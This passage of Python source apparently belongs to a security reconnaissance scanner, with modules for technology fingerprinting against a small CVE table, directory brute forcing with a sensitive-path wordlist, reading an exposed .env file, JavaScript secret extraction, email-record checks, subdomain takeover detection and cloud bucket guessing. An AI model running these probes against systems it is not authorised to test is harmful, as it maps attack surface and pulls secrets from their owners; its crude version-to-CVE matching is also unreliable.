    ('incapsula', 'Imperva/Incapsula', 'WAF', [r'incapsula', r'incap_ses']),
    ('sucuri', 'Sucuri', 'WAF', [r'sucuri', r'cloudproxy']),
    ('wordfence', 'Wordfence', 'WAF', [r'wordfence', r'wfvt_']),
    ('barracuda', 'Barracuda WAF', 'WAF', [r'barracuda']),
    ('f5', 'F5 BIG-IP', 'Load Balancer', [r'F5', r'BIG-IP', r'BigIP']),
    ('citrix', 'Citrix NetScaler', 'Load Balancer', [r'NetScaler', r'Citrix']),
    ('azure-frontdoor', 'Azure Front Door', 'CDN', [r'x-azure-ref', r'azurefd']),
    ('stackpath', 'StackPath', 'CDN', [r'stackpath']),

    # Languages & Runtimes
    ('php', 'PHP', 'Language', [r'PHP/([\d.]+)', r'X-Powered-By: PHP', r'\.php']),
    ('python', 'Python', 'Language', [r'Python/([\d.]+)', r'X-Powered-By: Python']),
    ('ruby', 'Ruby', 'Language', [r'Ruby/([\d.]+)', r'X-Powered-By: Phusion Passenger']),
    ('java', 'Java', 'Language', [r'Java/([\d.]+)', r'X-Powered-By: Servlet']),
    ('asp.net', 'ASP.NET', 'Framework', [r'ASP\.NET(?:/([\d.]+))?', r'X-AspNet-Version', r'X-Powered-By: ASP\.NET']),
    ('nodejs', 'Node.js', 'Runtime', [r'Node\.?(?:js)?/([\d.]+)', r'X-Powered-By: Express']),
    ('perl', 'Perl', 'Language', [r'Perl/([\d.]+)']),
    ('go', 'Go', 'Language', [r'Go/([\d.]+)']),
    ('rust', 'Rust', 'Language', [r'actix', r'rocket', r'warp']),
    ('dotnet', '.NET', 'Framework', [r'\.NET(?: Framework)?(?:/([\d.]+))?']),

    # Web Frameworks
    ('express', 'Express.js', 'Web Framework', [r'Express(?:/([\d.]+))?']),
    ('django', 'Django', 'Web Framework', [r'Django/([\d.]+)', r'csrftoken', r'django']),
    ('flask', 'Flask', 'Web Framework', [r'Flask(?:/([\d.]+))?', r'werkzeug']),
    ('rails', 'Ruby on Rails', 'Web Framework', [r'Rails/([\d.]+)', r'_rails_session']),
    ('laravel', 'Laravel', 'Web Framework', [r'laravel', r'XSRF-TOKEN']),
    ('spring', 'Spring Framework', 'Web Framework', [r'Spring(?:/([\d.]+))?', r'X-Application-Context']),
    ('symfony', 'Symfony', 'Web Framework', [r'Symfony(?:/([\d.]+))?']),
    ('fastapi', 'FastAPI', 'Web Framework', [r'fastapi', r'uvicorn']),
    ('nextjs', 'Next.js', 'Web Framework', [r'next(?:\.js)?(?:/([\d.]+))?', r'_next/', r'__next']),
    ('nuxtjs', 'Nuxt.js', 'Web Framework', [r'nuxt(?:\.js)?(?:/([\d.]+))?', r'_nuxt/']),
    ('gatsby', 'Gatsby', 'Web Framework', [r'gatsby(?:/([\d.]+))?']),
    ('django-rest', 'Django REST Framework', 'API Framework', [r'djangorestframework', r'DRF']),
    ('graphql', 'GraphQL', 'API', [r'graphql', r'__schema', r'query\s*\{']),

    # CMS
    ('wordpress', 'WordPress', 'CMS', [r'wp-content', r'wp-admin', r'WordPress(?:/([\d.]+))?', r'wp-json']),
    ('drupal', 'Drupal', 'CMS', [r'Drupal(?:/([\d.]+))?', r'X-Generator: Drupal']),
    ('joomla', 'Joomla', 'CMS', [r'Joomla(?:/([\d.]+))?', r'/administrator/']),
    ('magento', 'Magento', 'E-commerce', [r'Magento(?:/([\d.]+))?', r'mage/', r'mage-cache-storage']),
    ('shopify', 'Shopify', 'E-commerce', [r'Shopify', r'cdn\.shopify\.com']),
    ('woocommerce', 'WooCommerce', 'E-commerce', [r'woocommerce', r'wc-']),
    ('prestashop', 'PrestaShop', 'E-commerce', [r'PrestaShop(?:/([\d.]+))?']),
    ('ghost', 'Ghost CMS', 'CMS', [r'ghost(?:/([\d.]+))?', r'ghost-']),
    ('contentful', 'Contentful', 'CMS', [r'contentful', r'ctfl']),
    ('strapi', 'Strapi', 'CMS', [r'strapi(?:/([\d.]+))?', r'admin/strapi']),
    ('typo3', 'TYPO3', 'CMS', [r'TYPO3(?:/([\d.]+))?']),

    # JavaScript Frameworks
    ('react', 'React', 'JavaScript Framework', [r'react(?:\.production\.min\.js|/([\d.]+))', r'_reactRoot', r'data-reactroot']),
    ('angular', 'Angular', 'JavaScript Framework', [r'angular(?:\.min\.js)?(?:/([\d.]+))?', r'ng-version', r'ng-app']),
    ('vue', 'Vue.js', 'JavaScript Framework', [r'vue(?:\.min\.js)?(?:/([\d.]+))?', r'Vue(?:/([\d.]+))?', r'data-v-']),
    ('svelte', 'Svelte', 'JavaScript Framework', [r'svelte(?:/([\d.]+))?', r'__svelte']),
    ('backbone', 'Backbone.js', 'JavaScript Framework', [r'backbone(?:\.min\.js)?(?:/([\d.]+))?']),
    ('ember', 'Ember.js', 'JavaScript Framework', [r'ember(?:\.min\.js)?(?:/([\d.]+))?']),
    ('preact', 'Preact', 'JavaScript Framework', [r'preact(?:/([\d.]+))?']),
    ('jquery', 'jQuery', 'JavaScript Library', [r'jquery[.-]?([\d.]+)?\.min\.js', r'jQuery v([\d.]+)', r'jquery']),
    ('lodash', 'Lodash', 'JavaScript Library', [r'lodash(?:\.min\.js)?(?:/([\d.]+))?']),
    ('moment', 'Moment.js', 'JavaScript Library', [r'moment(?:\.min\.js)?(?:/([\d.]+))?']),
    ('axios', 'Axios', 'JavaScript Library', [r'axios(?:\.min\.js)?(?:/([\d.]+))?']),

    # CSS Frameworks
    ('bootstrap', 'Bootstrap', 'CSS Framework', [r'bootstrap(?:\.min\.css)?(?:/([\d.]+))?', r'bootstrap/([\d.]+)']),
    ('tailwind', 'Tailwind CSS', 'CSS Framework', [r'tailwind(?:css)?(?:/([\d.]+))?']),
    ('fontawesome', 'Font Awesome', 'Icon Library', [r'font-?awesome(?:/([\d.]+))?']),
    ('material', 'Material Design', 'CSS Framework', [r'material(?:-design)?(?:/([\d.]+))?']),
    ('bulma', 'Bulma', 'CSS Framework', [r'bulma(?:/([\d.]+))?']),

    # Databases & Cache
    ('mysql', 'MySQL', 'Database', [r'MySQL', r'mysql', r'mysqlnd']),
    ('postgresql', 'PostgreSQL', 'Database', [r'PostgreSQL', r'postgres']),
    ('mongodb', 'MongoDB', 'Database', [r'MongoDB', r'mongo']),
    ('redis', 'Redis', 'Cache/Database', [r'redis(?:/([\d.]+))?']),
    ('memcached', 'Memcached', 'Cache', [r'memcached(?:/([\d.]+))?']),
    ('elasticsearch', 'Elasticsearch', 'Search Engine', [r'elasticsearch', r'elastic']),
    ('cassandra', 'Apache Cassandra', 'Database', [r'Cassandra(?:/([\d.]+))?']),
    ('couchdb', 'CouchDB', 'Database', [r'CouchDB(?:/([\d.]+))?']),

    # Message Queues
    ('rabbitmq', 'RabbitMQ', 'Message Queue', [r'RabbitMQ(?:/([\d.]+))?']),
    ('kafka', 'Apache Kafka', 'Message Queue', [r'Kafka(?:/([\d.]+))?']),
    ('activemq', 'Apache ActiveMQ', 'Message Queue', [r'ActiveMQ(?:/([\d.]+))?']),

    # Analytics & Tracking
    ('google-analytics', 'Google Analytics', 'Analytics', [r'google-analytics\.com', r'ga\.js', r'analytics\.js', r'gtag']),
    ('google-tagmanager', 'Google Tag Manager', 'Analytics', [r'googletagmanager\.com', r'gtm\.js']),
    ('hotjar', 'Hotjar', 'Analytics', [r'hotjar\.com', r'hj\(']),
    ('segment', 'Segment', 'Analytics', [r'segment\.com', r'analytics\.load']),
    ('mixpanel', 'Mixpanel', 'Analytics', [r'mixpanel\.com', r'mixpanel\.init']),
    ('newrelic', 'New Relic', 'Monitoring', [r'newrelic\.com', r'nr-']),
    ('sentry', 'Sentry', 'Error Tracking', [r'sentry\.io', r'Raven\.config']),
    ('datadog', 'Datadog', 'Monitoring', [r'datadoghq\.com', r'DD_RUM']),
    ('rollbar', 'Rollbar', 'Error Tracking', [r'rollbar\.com', r'Rollbar\.init']),

    # Security
    ('recaptcha', 'Google reCAPTCHA', 'Security', [r'recaptcha', r'g-recaptcha']),
    ('hcaptcha', 'hCaptcha', 'Security', [r'hcaptcha', r'h-captcha']),
    ('turnstile', 'Cloudflare Turnstile', 'Security', [r'turnstile', r'cf-turnstile']),

    # Miscellaneous
    ('varnish', 'Varnish Cache', 'Cache', [r'Varnish(?:/([\d.]+))?']),
    ('haproxy', 'HAProxy', 'Load Balancer', [r'HAProxy(?:/([\d.]+))?']),
    ('elb', 'AWS ELB', 'Load Balancer', [r'AWSELB', r'awselb']),
    ('consul', 'HashiCorp Consul', 'Service Mesh', [r'consul(?:/([\d.]+))?']),
    ('kubernetes', 'Kubernetes', 'Container Orchestration', [r'kubernetes', r'kubectl']),
    ('docker', 'Docker', 'Containerization', [r'docker', r'Docker']),
    ('terraform', 'Terraform', 'IaC', [r'terraform']),
    ('ansible', 'Ansible', 'Configuration Management', [r'ansible']),
    ('grafana', 'Grafana', 'Monitoring', [r'grafana(?:/([\d.]+))?']),
    ('prometheus', 'Prometheus', 'Monitoring', [r'prometheus(?:/([\d.]+))?']),
    ('kibana', 'Kibana', 'Visualization', [r'kibana(?:/([\d.]+))?']),
    ('jenkins', 'Jenkins', 'CI/CD', [r'jenkins(?:/([\d.]+))?']),
    ('gitlab', 'GitLab', 'DevOps', [r'gitlab(?:/([\d.]+))?']),
    ('github', 'GitHub', 'DevOps', [r'github\.com']),
    ('bitbucket', 'Bitbucket', 'DevOps', [r'bitbucket']),
]

# Known vulnerable versions (CVE mappings)
VULNERABLE_VERSIONS = {
    'nginx': {
        '1.21.0': ['CVE-2021-23017', 'DNS resolver off-by-one'],
        '1.20.0': ['CVE-2021-23017', 'DNS resolver vulnerability'],
        '1.19.0': ['CVE-2020-36391', 'HTTP/2 vulnerability'],
    },
    'apache': {
        '2.4.49': ['CVE-2021-41773', 'Path traversal'],
        '2.4.50': ['CVE-2021-42013', 'Path traversal bypass'],
        '2.4.46': ['CVE-2021-40438', 'SSRF via mod_proxy'],
    },
    'php': {
        '7.4.0': ['CVE-2021-21702', 'SSRF in SOAP'],
        '7.3.0': ['CVE-2020-7068', 'Null pointer dereference'],
        '8.0.0': ['CVE-2021-21705', 'SSRF in FILTER_VALIDATE_URL'],
    },
    'wordpress': {
        '5.7.0': ['CVE-2021-29447', 'XXE in Media Library'],
        '5.6.0': ['CVE-2021-29450', 'SQL Injection in WP_Query'],
        '5.5.0': ['CVE-2020-28035', 'Prototype pollution in lodash'],
    },
    'jquery': {
        '1.9.0': ['CVE-2020-11022', 'XSS in htmlPrefilter'],
        '1.8.0': ['CVE-2019-11358', 'Prototype pollution'],
        '2.0.0': ['CVE-2020-11023', 'XSS in jQuery.html()'],
    },
    'tomcat': {
        '9.0.0': ['CVE-2021-25329', 'Incomplete fix for CVE-2020-1938'],
        '8.5.0': ['CVE-2021-25122', 'Response mix-up with h2c'],
        '7.0.0': ['CVE-2021-24122', 'Information disclosure'],
    },
    'spring': {
        '5.3.0': ['CVE-2022-22965', 'Spring4Shell RCE'],
        '5.2.0': ['CVE-2021-22118', 'Local privilege escalation'],
    },
    'django': {
        '3.2.0': ['CVE-2021-35042', 'SQL Injection'],
        '3.1.0': ['CVE-2021-33203', 'Directory traversal'],
        '2.2.0': ['CVE-2021-33571', 'URL validation bypass'],
    },
    'laravel': {
        '8.0.0': ['CVE-2021-3129', 'RCE via Ignition'],
        '7.0.0': ['CVE-2021-21263', 'Mass assignment bypass'],
    },
    'log4j': {
        '2.14.0': ['CVE-2021-44228', 'Log4Shell RCE - CRITICAL'],
        '2.15.0': ['CVE-2021-45046', 'Log4Shell bypass'],
    },
    'openssl': {
        '1.1.1': ['CVE-2022-0778', 'Infinite loop in BN_mod_sqrt'],
        '1.0.2': ['CVE-2021-3449', 'NULL pointer dereference'],
    },
}

def run_tech_module(target):
    log('info', f'[TECH] Detecting technologies for {target}')
    tech_data = {'technologies': [], 'outdated': [], 'vulnerabilities': []}
    collected = set()
    try:
        if REQUESTS_AVAILABLE:
            # Check multiple pages for better detection
            urls_to_check = [
                f'https://{target}',
                f'https://{target}/login',
                f'https://{target}/admin',
                f'https://{target}/api',
            ]

            for url in urls_to_check:
                try:
                    r = req_lib.get(url, timeout=8, verify=False, headers={'User-Agent': 'Mozilla/5.0 INFOSEC Recon'}, allow_redirects=True)
                    body = r.text[:100000]
                    headers_str = str(r.headers)
                    combined = body + '\n' + headers_str

                    # Also check response headers individually
                    for header_name, header_value in r.headers.items():
                        combined += f'\n{header_name}: {header_value}'

                    for key, name, category, patterns in TECH_PATTERNS:
                        if name in collected:
                            continue
                        for pat in patterns:
                            m = re.search(pat, combined, re.IGNORECASE)
                            if m:
                                ver = m.group(1) if m.lastindex and m.group(1) else 'detected'

                                # Clean version string
                                if ver and ver != 'detected':
                                    ver = ver.strip('.')

                                tech_entry = {
                                    'name': name,
                                    'version': ver,
                                    'category': category,
                                    'confidence': 'high' if ver != 'detected' else 'medium',
                                    'source': url
                                }

                                collected.add(name)
                                tech_data['technologies'].append(tech_entry)
                                log('ok', f'[TECH] Detected: {name} {ver} ({category})')

                                # Check for known vulnerabilities
                                if ver and ver != 'detected' and key in VULNERABLE_VERSIONS:
                                    for vuln_ver, vuln_info in VULNERABLE_VERSIONS[key].items():
                                        if ver.startswith(vuln_ver.rsplit('.', 1)[0]):
                                            cve_id, description = vuln_info
                                            tech_data['vulnerabilities'].append({
                                                'technology': name,
                                                'version': ver,
                                                'cve': cve_id,
                                                'description': description,
                                                'severity': 'critical' if 'RCE' in description or 'CRITICAL' in description else 'high'
                                            })
                                            add_finding(
                                                'critical' if 'RCE' in description or 'CRITICAL' in description else 'high',
                                                f'Outdated {name} v{ver} - {cve_id}',
                                                sub=f'{name} version {ver} has known vulnerability: {description}',
                                                asset=target, cve=cve_id,
                                                cvss='9.8' if 'RCE' in description else '7.5',
                                                exploit='PUBLIC', owasp='A06', mitre='T1190',
                                                details=f'Detected {name} version {ver} which is affected by {cve_id}: {description}. '
                                                        f'Immediate update is recommended to patch this security vulnerability.'
                                            )
                                            log('err', f'[TECH] VULNERABLE: {name} v{ver} - {cve_id}: {description}')
                                break

                    # Check for outdated versions (no CVE but old)
                    for tech in tech_data['technologies']:
                        if tech['version'] and tech['version'] != 'detected':
                            # Check if version is very old (e.g., major version < current - 2)
                            try:
                                major = int(tech['version'].split('.')[0])
                                if tech['name'] == 'PHP' and major < 8:
                                    tech_data['outdated'].append({
                                        'name': tech['name'],
                                        'version': tech['version'],
                                        'recommendation': 'Upgrade to PHP 8.x for security and performance'
                                    })
                                elif tech['name'] == 'Nginx' and major < 1:
                                    tech_data['outdated'].append({
                                        'name': tech['name'],
                                        'version': tech['version'],
                                        'recommendation': 'Upgrade to latest stable Nginx version'
                                    })
                                elif tech['name'] == 'Apache HTTP Server' and major < 2:
                                    tech_data['outdated'].append({
                                        'name': tech['name'],
                                        'version': tech['version'],
                                        'recommendation': 'Upgrade to Apache 2.4.x or later'
                                    })
                            except (ValueError, IndexError):
                                pass

                except Exception as e:
                    log('debug', f'[TECH] Failed to check {url}: {e}')

            # Additional detection from page source
            try:
                r = req_lib.get(f'https://{target}', timeout=8, verify=False)
                soup = BeautifulSoup(r.text, 'html.parser') if BeautifulSoup else None

                if soup:
                    # Check meta tags
                    for meta in soup.find_all('meta'):
                        generator = meta.get('name', '').lower()
                        if generator == 'generator':
                            content = meta.get('content', '')
                            if content and content not in collected:
                                collected.add(content)
                                tech_data['technologies'].append({
                                    'name': content.split(' ')[0],
                                    'version': 'detected',
                                    'category': 'CMS/Generator',
                                    'confidence': 'high',
                                    'source': 'meta generator'
                                })

                    # Check script sources for more JS libraries
                    for script in soup.find_all('script', src=True):
                        src = script['src']
                        for key, name, category, patterns in TECH_PATTERNS:
                            if name not in collected:
                                for pat in patterns:
                                    if re.search(pat, src, re.IGNORECASE):
                                        collected.add(name)
                                        tech_data['technologies'].append({
                                            'name': name,
                                            'version': 'detected',
                                            'category': category,
                                            'confidence': 'medium',
                                            'source': f'script: {src[:50]}'
                                        })
                                        break

            except Exception as e:
                log('debug', f'[TECH] Additional detection failed: {e}')

            # Summary
            total = len(tech_data['technologies'])
            outdated = len(tech_data['outdated'])
            vulns = len(tech_data['vulnerabilities'])
            log('ok', f'[TECH] Detected {total} technologies, {outdated} outdated, {vulns} with known vulnerabilities')

            # NVD CVE enrichment for detected technologies
            tech_data['nvd_cves'] = []
            existing_cve_ids = set(v['cve'] for v in tech_data['vulnerabilities'])
            for tech in tech_data['technologies']:
                if tech.get('version') and tech['version'] != 'detected':
                    nvd_results = run_nvd_lookup(tech['name'], tech['version'])
                    for cve in nvd_results:
                        if cve['cve'] not in existing_cve_ids:
                            existing_cve_ids.add(cve['cve'])
                            tech_data['nvd_cves'].append({
                                'technology': tech['name'],
                                'version': tech['version'],
                                'cve': cve['cve'],
                                'cvss': cve['cvss'],
                                'description': cve['desc'],
                                'category': tech.get('category', 'Unknown')
                            })
                            add_finding('high', f'{tech["name"]} v{tech["version"]} - {cve["cve"]}',
                                sub=f'NVD: {cve["desc"]}',
                                asset=target, cve=cve['cve'], cvss=cve['cvss'],
                                exploit='CHECK', owasp='A06', mitre='T1190',
                                details=f'NVD lookup found {cve["cve"]} (CVSS {cve["cvss"]}) for {tech["name"]} version {tech["version"]}: {cve["desc"]}')
            if tech_data['nvd_cves']:
                log('ok', f'[TECH] NVD lookup found {len(tech_data["nvd_cves"])} additional CVEs')

            # Add finding if outdated tech detected
            if outdated > 0:
                add_finding('medium', f'{outdated} outdated technologies detected',
                    sub=f'Found {outdated} technologies that should be updated',
                    asset=target, cvss='5.0', owasp='A06', mitre='T1190',
                    details='The following technologies are outdated:\n' +
                            '\n'.join([f'- {t["name"]} {t["version"]}: {t["recommendation"]}' for t in tech_data['outdated'][:5]])
                )

    except Exception as e:
        log('err', f'[TECH] Module error: {e}')
    with LOCK:
        scan_state['tech_data'] = tech_data
    set_progress('tech', 100)

# ─── WHOIS MODULE ──────────────────────────────────────────────────────────────
def run_whois_module(target):
    log('info', f'[WHOIS] Looking up WHOIS data for {target}')
    whois_data = {'error': 'WHOIS lookup not available without python-whois library'}
    try:
        import whois as whois_lib
        w = whois_lib.whois(target)
        if w:
            whois_data = {
                'registrar': w.registrar or '',
                'created': str(w.creation_date)[:25] if w.creation_date else '',
                'expires': str(w.expiration_date)[:25] if w.expiration_date else '',
                'updated': str(w.updated_date)[:25] if w.updated_date else '',
                'registrant_org': w.org or '',
                'registrant_email': w.emails or '',
                'status': ', '.join(w.status) if w.status else '',
                'nameservers': w.name_servers or [],
            }
            log('ok', '[WHOIS] Data retrieved successfully')
    except ImportError:
        log('warn', '[WHOIS] python-whois not installed — skipping')
    except Exception as e:
        log('warn', f'[WHOIS] Lookup failed: {e}')
    with LOCK:
        scan_state['whois_data'] = whois_data
    set_progress('whois', 100)

# ─── DIRECTORY BRUTE FORCE MODULE ─────────────────────────────────────────────
DIR_WORDLIST = ['admin','login','wp-admin','wp-content','uploads','backup','.git','.env','config','api','v1','v2','graphql','swagger','docs','health','status','robots.txt','sitemap.xml','crossdomain.xml','clientaccesspolicy.xml','.well-known','web.config','phpinfo.php','test','debug','console','dashboard','panel','cpanel','plesk','phpmyadmin','adminer','pgadmin','mysql','sql','db','database','install','setup','config.php','configuration','credentials','password','secret','token','key','cert','ssl','logs','log','error','error_log','access_log','access','tmp','temp','cache','backup.sql','dump.sql','export.sql','data.sql','db.sql','db_backup.sql','bak','old','new','dev','stage','testing','demo','sample','example','index.html','index.php','default.aspx','server-status','server-info']

def run_directory_module(target):
    log('info', f'[DIRS] Brute-forcing directories on {target}')
    dir_data = []
    try:
        if REQUESTS_AVAILABLE:
            with ThreadPoolExecutor(max_workers=10) as executor:
                def check_path(path):
                    if not scan_state.get('scanning'):
                        return None
                    for proto in ('https', 'http'):
                        url = f'{proto}://{target}/{path}'
                        try:
                            r = req_lib.get(url, timeout=5, verify=False, allow_redirects=False)
                            if r.status_code in (200, 301, 302, 401, 403, 500):
                                log('ok', f'[DIRS] {url} -> {r.status_code}')
                                return {'path': f'/{path}', 'status': r.status_code, 'size': len(r.content)}
                        except Exception:
                            pass
                    return None
                futures = [executor.submit(check_path, w) for w in DIR_WORDLIST]
                for f in as_completed(futures):
                    result = f.result()
                    if result:
                        dir_data.append(result)
            dir_data.sort(key=lambda x: x['path'])
            log('ok', f'[DIRS] Found {len(dir_data)} accessible paths')
            for d in dir_data:
                if d['status'] == 200 and d['path'] in ('/.git', '/.env', '/backup', '/admin'):
                    # Build real evidence from the response itself
                    evidence = (
                        f'Sensitive path accessible at: https://{target}{d["path"]}\n'
                        f'HTTP status: {d["status"]} | Response size: {d["size"]} bytes'
                    )
                    # For .env found here, parse body if available
                    if d['path'] == '/.env' and d['size'] > 0 and d['size'] < 100000:
                        try:
                            content = req_lib.get(f'https://{target}/.env', timeout=5, verify=False).text
                            env_lines = []
                            for line in content.splitlines()[:30]:
                                line = line.strip()
                                if line and not line.startswith('#') and '=' in line:
                                    k, _, v = line.partition('=')
                                    k = k.strip()
                                    v = v.strip().strip('"').strip("'")
                                    if re.match(r'^[A-Za-z_][A-Za-z0-9_]*$', k):
                                        red = (v[:4] + '…' + v[-2:]) if len(v) > 8 else '••••'
                                        env_lines.append(f'  - {k} = {red}')
                            if env_lines:
                                evidence += '\nVariables parsed (values redacted):\n' + '\n'.join(env_lines)
                        except Exception:
                            pass
                    add_finding('critical', f'Sensitive path exposed: {d["path"]}',
                        sub=f'Accessible resource at {d["path"]} ({d["size"]} bytes)',
                        asset=f'{target}{d["path"]}', cvss='8.0', exploit='PUBLIC', owasp='A01', mitre='T1595',
                        details=evidence)
        else:
            log('warn', '[DIRS] requests library not available')
    except Exception as e:
        log('err', f'[DIRS] Error: {e}')
    with LOCK:
        scan_state['dir_data'] = dir_data
    set_progress('dirs', 100)

# ─── JS ENDPOINT EXTRACTION MODULE ─────────────────────────────────────────────
def run_js_module(target):
    log('info', f'[JS] Scanning JavaScript files on {target}')
    js_data = {'endpoints': [], 'sources': []}
    try:
        if REQUESTS_AVAILABLE:
            r = req_lib.get(f'https://{target}', timeout=8, verify=False, headers={'User-Agent': 'Mozilla/5.0'})
            scripts = re.findall(r'<script[^>]+src=[\'"]([^\'"]+)[\'"]', r.text, re.IGNORECASE)
            js_data['sources'] = scripts[:30]
            for src in scripts[:20]:
                if src.startswith('/'):
                    src = f'https://{target}{src}'
                elif src.startswith('//'):
                    src = f'https:{src}'
                try:
                    js_r = req_lib.get(src, timeout=5, verify=False)
                    text = js_r.text
                    endpoints = re.findall(r'["\'](/(?:api|v[12]|rest|graphql|service|endpoint|webhook)[a-zA-Z0-9_/-]*)["\']', text, re.IGNORECASE)
                    for ep in endpoints:
                        if ep not in js_data['endpoints']:
                            js_data['endpoints'].append(ep)
                    secrets_found = re.findall(r'(?:api[_-]?key|secret|token|password|jwt|bearer)\s*[:=]\s*["\'][a-zA-Z0-9_=+-]+["\']', text[:5000], re.IGNORECASE)
                    for s in secrets_found:
                        log('warn', f'[JS] Potential secret in {src}')
                        add_finding('high', f'Hardcoded secret in JavaScript: {src}',
                            sub=f'Pattern: {s[:60]}', asset=src, cvss='6.5', owasp='A04', mitre='T1552')
                except Exception:
                    pass
            log('ok', f'[JS] Scanned {len(js_data["sources"])} JS files, extracted {len(js_data["endpoints"])} endpoints')
    except Exception as e:
        log('err', f'[JS] Error: {e}')
    with LOCK:
        scan_state['js_endpoints'] = js_data['endpoints']
    set_progress('js', 100)

# ─── WAYBACK MACHINE MODULE ────────────────────────────────────────────────────
def run_wayback_module(target):
    log('info', f'[WAYBACK] Querying Wayback Machine for {target}')
    wayback_urls = []
    try:
        if REQUESTS_AVAILABLE:
            r = req_lib.get(f'https://web.archive.org/cdx/search/cdx?url={target}/*&output=json&limit=200', timeout=15)
            if r.status_code == 200:
                data = r.json()
                if len(data) > 1:
                    urls = set()
                    for row in data[1:]:
                        if len(row) >= 6:
                            urls.add(row[2])
                    wayback_urls = sorted(urls)[:100]
                    log('ok', f'[WAYBACK] Retrieved {len(wayback_urls)} historical URLs')
                    for u in wayback_urls[:10]:
                        if any(kw in u.lower() for kw in ['api','admin','backup','config','cgi','phpinfo','test','debug']):
                            add_finding('medium', f'Sensitive URL in Wayback Machine: {u}',
                                sub=f'Historical snapshot exposes potentially sensitive endpoint', asset=u, cvss='4.0', owasp='A01')
    except Exception as e:
        log('warn', f'[WAYBACK] Query failed: {e}')
    with LOCK:
        scan_state['wayback_urls'] = wayback_urls
    set_progress('wayback', 100)

# ─── EMAIL SECURITY MODULE ─────────────────────────────────────────────────────
def run_emailsec_module(target):
    log('info', f'[EMAILSEC] Checking email security for {target}')
    emailsec = {}
    if DNS_AVAILABLE:
        try:
            spf = dns.resolver.resolve(target, 'TXT', lifetime=4)
            for r in spf:
                txt = str(r)
                if 'v=spf1' in txt:
                    emailsec['spf'] = txt[:200]
                    log('ok', f'[EMAILSEC] SPF record found')
                    if '~all' in txt:
                        log('warn', '[EMAILSEC] SPF softfail (~all) — not fully hardened')
                    elif '-all' in txt:
                        log('ok', '[EMAILSEC] SPF hardfail (-all) configured')
                    else:
                        log('warn', '[EMAILSEC] SPF missing hardfail (-all)')
                    break
            if 'spf' not in emailsec:
                emailsec['spf'] = ''
                log('warn', '[EMAILSEC] No SPF record found')
        except Exception:
            emailsec['spf'] = ''
            log('warn', '[EMAILSEC] No SPF record found')
        try:
            dmarc = dns.resolver.resolve(f'_dmarc.{target}', 'TXT', lifetime=4)
            for r in dmarc:
                txt = str(r)
                if 'v=DMARC1' in txt:
                    emailsec['dmarc'] = txt[:200]
                    log('ok', f'[EMAILSEC] DMARC record found')
                    if 'p=none' in txt:
                        log('warn', '[EMAILSEC] DMARC policy p=none — no enforcement')
                    elif 'p=quarantine' in txt:
                        log('ok', '[EMAILSEC] DMARC policy p=quarantine')
                    elif 'p=reject' in txt:
                        log('ok', '[EMAILSEC] DMARC policy p=reject — strict')
                    break
            if 'dmarc' not in emailsec:
                emailsec['dmarc'] = ''
                log('warn', '[EMAILSEC] No DMARC record found')
        except Exception:
            emailsec['dmarc'] = ''
            log('warn', '[EMAILSEC] No DMARC record found')
        try:
            dkim = dns.resolver.resolve(f'*._domainkey.{target}', 'TXT', lifetime=4)
            if dkim:
                emailsec['dkim'] = 'DKIM record(s) found'
                log('ok', '[EMAILSEC] DKIM record found')
        except Exception:
            emailsec['dkim'] = ''
            log('warn', '[EMAILSEC] No DKIM record found')
        if not emailsec.get('spf'):
            add_finding('medium', 'Missing SPF record',
                sub=f'Target domain {target} has no SPF record, making it vulnerable to email spoofing',
                asset=target, cvss='5.0', owasp='A05')
        if not emailsec.get('dmarc'):
            add_finding('medium', 'Missing DMARC record',
                sub=f'Target domain {target} has no DMARC record', asset=target, cvss='5.0', owasp='A05')
    else:
        log('warn', '[EMAILSEC] dnspython not available')
        emailsec = {'spf': '', 'dmarc': '', 'dkim': ''}
    with LOCK:
        scan_state['emailsec_data'] = emailsec
    set_progress('emailsec', 100)

# ─── SUBDOMAIN TAKEOVER MODULE ─────────────────────────────────────────────────
TAKEOVER_SERVICES = {
    'github.com': 'GitHub Pages',
    's3.amazonaws.com': 'AWS S3',
    's3-website': 'AWS S3 Website',
    'cloudfront.net': 'AWS CloudFront',
    'herokuapp.com': 'Heroku',
    'firebaseio.com': 'Firebase',
    'surge.sh': 'Surge',
    'pantheon.io': 'Pantheon',
    'freshdesk.com': 'Freshdesk',
    'zendesk.com': 'Zendesk',
    'unbounce.com': 'Unbounce',
    'statuspage.io': 'StatusPage',
    'atlassian.net': 'Atlassian',
    'azurewebsites.net': 'Azure App Service',
    'trafficmanager.net': 'Azure Traffic Manager',
    'cloudapp.net': 'Azure Cloud Services',
    'elasticbeanstalk.com': 'AWS Elastic Beanstalk',
    'netlify.app': 'Netlify',
    'vercel.app': 'Vercel',
    'pages.dev': 'Cloudflare Pages',
    'fly.dev': 'Fly.io',
    'render.com': 'Render',
}

def run_takeover_module(target):
    log('info', f'[TAKEOVER] Checking for subdomain takeover vulnerabilities')
    takeover_data = []
    with LOCK:
        assets = list(scan_state.get('assets', []))
    for asset in assets:
        fqdn = asset.get('fqdn', '')
        if not fqdn:
            continue
        try:
            cname = ''
            if DNS_AVAILABLE:
                try:
                    answers = dns.resolver.resolve(fqdn, 'CNAME', lifetime=4)
                    cname = str(answers[0].target).rstrip('.')
                except Exception:
                    pass
            if cname:
                for domain, service in TAKEOVER_SERVICES.items():
                    if domain in cname.lower():
                        takeover_data.append({'subdomain': fqdn, 'service': service, 'cname': cname})
                        add_finding('high', f'Potential subdomain takeover: {fqdn}',
                            sub=f'{fqdn} has CNAME to {cname} pointing to {service}',
                            asset=fqdn, cvss='7.5', exploit='PUBLIC', owasp='A05', mitre='T1584')
                        log('warn', f'[TAKEOVER] {fqdn} -> {cname} (potential {service} takeover)')
                        break
        except Exception:
            pass
    log('ok', f'[TAKEOVER] Checked {len(assets)} assets — {len(takeover_data)} potential takeovers')
    with LOCK:
        scan_state['takeover_data'] = takeover_data
    set_progress('takeover', 100)

# ─── CLOUD STORAGE MODULE ──────────────────────────────────────────────────────
def run_cloud_module(target):
    log('info', f'[CLOUD] Checking cloud storage exposures for {target}')
    cloud_data = []
    sanitized = re.sub(r'[^a-zA-Z0-9]', '', target.split('.')[0])
    bucket_names = [f'{sanitized}', f'{sanitized}-backup', f'{sanitized}-data', f'{sanitized}-assets', f'{sanitized}-media', f'{sanitized}-public', f'{sanitized}-private', f'{sanitized}-uploads', f'{sanitized}-files', f'{sanitized}-static']
    if REQUESTS_AVAILABLE:
        for name in bucket_names:
            if not scan_state.get('scanning'):
                break
            for endpoint, provider in [
                (f'https://{name}.s3.amazonaws.com', 'AWS S3'),
                (f'https://{name}.s3.us-east-1.amazonaws.com', 'AWS S3'),
                (f'https://{name}.storage.googleapis.com', 'Google Cloud'),
